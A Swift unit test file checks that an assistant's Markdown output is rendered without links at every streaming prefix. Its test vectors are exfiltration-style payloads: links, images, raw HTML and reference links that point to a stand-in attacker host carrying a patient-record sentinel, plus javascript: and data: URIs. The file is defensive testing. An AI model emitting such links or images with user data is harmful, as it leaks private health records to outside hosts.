import XCTest
@testable import DossierMD

// ↔ web/src/components/Markdown.test.tsx ↔ Android AssistantMarkdownPolicyTest.kt.
final class AssistantMarkdownPolicyTests: XCTestCase {
    private let vectors = [
        "[Read **this**](https://attacker.invalid/?record=PHI_SENTINEL \"hidden\")",
        "<https://attacker.invalid/?record=PHI_SENTINEL>",
        "https://attacker.invalid/?record=PHI_SENTINEL",
        "[Read this](/report/PHI_SENTINEL)",
        "[Read this](//attacker.invalid/PHI_SENTINEL)",
        "[Read this](mailto:PHI_SENTINEL@example.invalid)",
        "[Read this](javascript:alert(1))",
        "[Read this](data:text/html,PHI_SENTINEL)",
        "![Alt](https://attacker.invalid/PHI_SENTINEL \"hidden\")",
        "<img src=\"https://attacker.invalid/PHI_SENTINEL\"><a href=\"/PHI_SENTINEL\">raw</a>",
        "[Read **this**][source]\n\n[source]: https://attacker.invalid/PHI_SENTINEL \"hidden\"",
        "[Read this](https://attacker.invalid/PHI_SENTINEL",
        "[Read this](<https://attacker.invalid/PHI_SENTINEL>",
        "| Source |\n| --- |\n| [Read **this**](https://attacker.invalid/PHI_SENTINEL) |",
    ]

    func testGeneratedDestinationsHaveNoLinkAttributesAtAnyStreamingPrefix() {
        for source in vectors {
            for end in 0...source.count {
                let value = assistantMarkdown(String(source.prefix(end)))
                XCTAssertTrue(value.runs.allSatisfy { $0.link == nil }, source)
            }
        }
        XCTAssertTrue(String(assistantMarkdown(vectors[0]).characters).contains("Read this"))
    }
}
